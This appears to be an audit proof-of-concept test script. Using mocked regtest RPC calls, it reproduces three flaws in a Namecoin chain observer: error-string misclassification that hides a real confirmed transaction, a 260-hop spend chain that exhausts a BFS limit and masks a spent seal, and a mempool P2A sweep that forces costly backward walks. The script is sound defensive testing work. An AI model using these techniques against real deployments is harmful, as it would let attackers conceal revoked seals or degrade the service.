#!/usr/bin/env python3
"""PoC H-10 (HIGH): ColdNamecoinObserver False-Positive `absent_txids` (Neutralizing Real 0x13),
Frameless `vout 0` BFS DoS (Masking `SEAL_SPENT`), & Step 2b P2A Mempool Amplification (D19-FIX-04).

Proves all 3 verified ColdNamecoinObserver defects:
  (a) `_check_txindex()` ignores `best_block_height < tip_height` (async TxIndex lag in nc28.0) AND
      `_is_rpc_not_found()` matches non-RPC transport/HTTP-429 errors ("rpc-5: broken pipe",
      "upstream-5: HTTP 429") and `-txindex=0` error text -> places a real confirmed `b2_reg_txid`
      in `absent_txids` with `node_reachable=True` (silently neutralizing a real confirmed 0x13!).
  (b) A 260-hop frameless spend chain from a revoked seal follows `vout 0` past `max_spend_hops (257)`
      -> sets `utxo_rpc_failed=True -> node_reachable=False` (CHAIN_UNHEALTHY), masking `SEAL_SPENT`!
  (c) Step 2b mempool `0x14` seeding (`nc_rpc_adapter.py:1831-1835`) checks `vin["txid"] in seed_ref_txids`
      without verifying `vout == 1` or non-P2A, allowing a P2A sweeper with fake `0x14` to trigger backward walks!

Refs:
  - tools/nc_rpc_adapter.py:183-217, 759-768, 1635-1645, 1829-1835, 1902-1918, 2006-2009

Exit 0 iff reproduced (with positive and negative controls).
"""
from __future__ import annotations

import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import build_refusal_matrix as rm
import nc_rpc_adapter as nca
import seallink_ref as sl


def main() -> int:
    gen = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"

    # ------------------------------------------------------------------
    # (a1) _is_rpc_not_found over-broad matching on transport/HTTP errors & -txindex=0 text
    # ------------------------------------------------------------------
    # Negative control: genuine transport error without "-5:" returns False
    assert nca._is_rpc_not_found(RuntimeError("rpc-4: broken pipe")) is False
    print("[NEG-A] _is_rpc_not_found('rpc-4: broken pipe') == False")

    # Positive control A1: "-5:" in node label or -txindex=0 message falsely returns True!
    assert nca._is_rpc_not_found(RuntimeError("rpc-5: broken pipe")) is True
    assert nca._is_rpc_not_found(RuntimeError("upstream-5: HTTP 429 rate limited")) is True
    assert nca._is_rpc_not_found(RuntimeError("No such mempool transaction. Use -txindex to enable blockchain transaction queries.")) is True
    print("[POS-A1] _is_rpc_not_found FALSELY returned True for 'rpc-5: broken pipe', 'upstream-5: HTTP 429', and -txindex=0 error!")

    # ------------------------------------------------------------------
    # (a2) Async txindex lag (synced=True, best_block_height=198 < tip=200) -> false absent_txids!
    # ------------------------------------------------------------------
    bh = {0: gen, 190: rm._h32("h10-bh190"), 199: rm._h32("h10-bh199"), 200: rm._h32("h10-bh200")}
    k = rm._kp("h10-k")
    spk_b = sl.compile_script_policy({"kind": "key", "pk": k["comp"]})[0]
    tx_fu = rm._h32("h10-fu")
    tx_13 = rm._h32("h10-0x13")
    unindexed_b2_tx = rm._h32("h10-b2-at-199")
    op13 = sl.encode_opreturn(0x13, rm._h32("h10-cid"), b2_reg_txid_hex=unindexed_b2_tx, b2_reg_vout=0, delay_blocks=144).hex()
    fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", spk_b, name=b"id/lag-a1", rand=b"\x01" * 20, value=b"{}").hex()
    u13_spk = sl.encode_name_output("NAME_UPDATE", spk_b, name=b"id/lag-a1", value=b"{}").hex()
    der_sig = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"
    raw_a = {
        tx_fu: {"txid": tx_fu, "blockhash": bh[190], "vin": [], "vout": [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": fu_spk}}]},
        tx_13: {"txid": tx_13, "blockhash": bh[199], "vin": [{"txid": tx_fu, "vout": 0, "txinwitness": [der_sig, k["comp"]]}], "vout": [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": u13_spk}}, {"n": 1, "value_sat": 0, "scriptPubKey": {"hex": op13}}]},
    }
    def rpc_lag(m: str, *args):
        if m == "getblockchaininfo":
            return {"chain": "regtest", "blocks": 200, "headers": 200, "bestblockhash": bh[200], "initialblockdownload": False, "mediantime": 1700012000}
        if m == "getindexinfo":
            # txindex reports synced=True while lagging 2 blocks behind tip (198 < 200)!
            return {"txindex": {"synced": True, "best_block_height": 198}}
        if m == "getblockhash":
            return bh[int(args[0])]
        if m == "getblockheader":
            h = next(kh for kh, vh in bh.items() if vh == args[0])
            return {"hash": args[0], "height": h, "confirmations": 201 - h, "time": 1700000000 + h * 60, "mediantime": 1700000000 + h * 60}
        if m == "getrawmempool":
            return []
        if m == "name_history":
            return [{"name": "id/lag-a1", "txid": tx_fu, "vout": 0, "height": 190}, {"name": "id/lag-a1", "txid": tx_13, "vout": 0, "height": 199}]
        if m == "getrawtransaction":
            if args[0] in raw_a:
                return raw_a[args[0]]
            # Real tx confirmed at h=199 returns -5 because txindex is at 198!
            raise RuntimeError("error code: -5 No such mempool or blockchain transaction")
        if m == "gettxout":
            return None
        return {}

    obs_lag = nca.ColdNamecoinObserver(rpc_lag, [("p", rpc_lag)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_lag = obs_lag.build_chain_view(extra_names=["id/lag-a1"])
    assert cv_lag["txindex"] is True and cv_lag["node_reachable"] is True, cv_lag
    assert unindexed_b2_tx in cv_lag.get("absent_txids", []), cv_lag.get("absent_txids")
    print(f"[POS-A2] Async txindex lag (best_block_height=198 < tip=200): txindex=True, node_reachable=True, and real confirmed b2_reg_txid marked in absent_txids!")

    # ------------------------------------------------------------------
    # (b) 260-hop frameless spend chain from a revoked seal -> node_reachable=False (masks SEAL_SPENT!)
    # ------------------------------------------------------------------
    seal_tx = rm._h32("h10-seal-tx")
    hop_txs = [seal_tx] + [rm._h32(f"h10-hop-{i}") for i in range(1, 261)]
    raw_b: dict[str, dict] = {
        seal_tx: {"txid": seal_tx, "blockhash": bh[190], "vin": [], "vout": [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": spk_b.hex()}}]}
    }
    spender_map: dict[str, str] = {}
    for i in range(1, 261):
        prev_t, cur_t = hop_txs[i - 1], hop_txs[i]
        spender_map[prev_t] = cur_t
        raw_b[cur_t] = {
            "txid": cur_t, "blockhash": bh[199],
            "vin": [{"txid": prev_t, "vout": 0, "txinwitness": [der_sig, k["comp"]]}],
            "vout": [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": spk_b.hex()}}],
        }
    def rpc_bfs(m: str, *args):
        if m == "getblockchaininfo":
            return {"chain": "regtest", "blocks": 200, "headers": 200, "bestblockhash": bh[200], "initialblockdownload": False, "mediantime": 1700012000}
        if m == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": 200}}
        if m == "getblockhash":
            return bh[int(args[0])]
        if m == "getblockheader":
            h = next(kh for kh, vh in bh.items() if vh == args[0])
            return {"hash": args[0], "height": h, "confirmations": 201 - h, "time": 1700000000 + h * 60, "mediantime": 1700000000 + h * 60}
        if m == "getrawmempool":
            return []
        if m == "getrawtransaction":
            if args[0] in raw_b:
                return raw_b[args[0]]
            raise RuntimeError("error code: -5")
        if m == "gettxspendingprevout":
            sp = spender_map.get(args[0][0]["txid"])
            return [{"txid": args[0][0]["txid"], "vout": 0, **({"spendingtxid": sp} if sp else {})}]
        if m == "gettxout":
            # Final hop 260 is unspent, all prior hops are spent -> None
            return {"scriptPubKey": {"hex": spk_b.hex()}, "confirmations": 2} if args[0] == hop_txs[-1] else None
        if m == "getblock":
            return {"tx": list(raw_b.values()) if args[0] == bh[199] else []}
        return {}

    obs_bfs = nca.ColdNamecoinObserver(rpc_bfs, [("p", rpc_bfs)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_bfs = obs_bfs.build_chain_view(extra_outpoints=[(seal_tx, 0)])
    assert cv_bfs["node_reachable"] is False, f"[POS-B] Expected node_reachable=False on 260-hop frameless spend, got {cv_bfs['node_reachable']}"
    print(f"[POS-B] 260-hop frameless spend from revoked seal hit hop > 257 -> node_reachable={cv_bfs['node_reachable']} (CHAIN_UNHEALTHY masks SEAL_SPENT!)")

    # ------------------------------------------------------------------
    # (c) Step 2b mempool 0x14 seeding accepts P2A vout=2 spend without checking vout==1!
    # ------------------------------------------------------------------
    legit_0x14 = rm._h32("h10-legit-0x14")
    p2a_sweep_mp = rm._h32("h10-p2a-sweep")
    att_chain = [rm._h32(f"h10-att-{i}") for i in range(15)]
    op14_fake = sl.encode_opreturn(0x14, rm._h32("h10-fake14")).hex()
    raw_c: dict[str, dict] = {
        legit_0x14: {
            "txid": legit_0x14, "blockhash": bh[199], "vin": [],
            "vout": [
                {"n": 0, "value_sat": 0, "scriptPubKey": {"hex": op14_fake}},
                {"n": 1, "value_sat": 1000, "scriptPubKey": {"hex": spk_b.hex()}},
                {"n": 2, "value_sat": 240, "scriptPubKey": {"hex": sl.P2A_SCRIPTPUBKEY.hex()}},
            ],
        },
    }
    for i, tid in enumerate(att_chain):
        prev_in = [{"txid": att_chain[i - 1], "vout": 1}] if i > 0 else []
        raw_c[tid] = {
            "txid": tid, "blockhash": bh[190], "vin": prev_in,
            "vout": [{"n": 0, "value_sat": 0, "scriptPubKey": {"hex": op14_fake}}, {"n": 1, "value_sat": 1000, "scriptPubKey": {"hex": spk_b.hex()}}],
        }
    # Mempool tx sweeps ONLY P2A vout=2 of legit_0x14, plus attaches an attacker's 15-tx chain on vin[1]!
    raw_c[p2a_sweep_mp] = {
        "txid": p2a_sweep_mp,
        "vin": [{"txid": legit_0x14, "vout": 2}, {"txid": att_chain[-1], "vout": 1}],
        "vout": [{"n": 0, "value_sat": 0, "scriptPubKey": {"hex": op14_fake}}, {"n": 1, "value_sat": 1000, "scriptPubKey": {"hex": spk_b.hex()}}],
    }
    fetched_att: list[str] = []
    def rpc_p2a(m: str, *args):
        if m == "getblockchaininfo":
            return {"chain": "regtest", "blocks": 200, "headers": 200, "bestblockhash": bh[200], "initialblockdownload": False, "mediantime": 1700012000}
        if m == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": 200}}
        if m == "getblockhash":
            return bh[int(args[0])]
        if m == "getblockheader":
            h = next(kh for kh, vh in bh.items() if vh == args[0])
            return {"hash": args[0], "height": h, "confirmations": 201 - h, "time": 1700000000 + h * 60, "mediantime": 1700000000 + h * 60}
        if m == "getrawmempool":
            return [p2a_sweep_mp]
        if m == "getrawtransaction":
            if args[0] in att_chain:
                fetched_att.append(args[0])
            if args[0] in raw_c:
                return raw_c[args[0]]
            raise RuntimeError("error code: -5")
        if m == "gettxout":
            return {"scriptPubKey": {"hex": spk_b.hex()}, "confirmations": 2}
        return {}

    obs_p2a = nca.ColdNamecoinObserver(rpc_p2a, [("p", rpc_p2a)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    obs_p2a.build_chain_view(extra_txids=[legit_0x14])
    assert len(set(fetched_att)) == len(att_chain), f"[POS-C] Expected Step 2b to walk all {len(att_chain)} attacker txs via P2A sweep, fetched {len(set(fetched_att))}"
    print(f"[POS-C] Step 2b P2A vout=2 mempool sweeper forced backward walk of ALL {len(set(fetched_att))} unrelated attacker txs!")

    print("PASS: H-10 reproduced cleanly.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
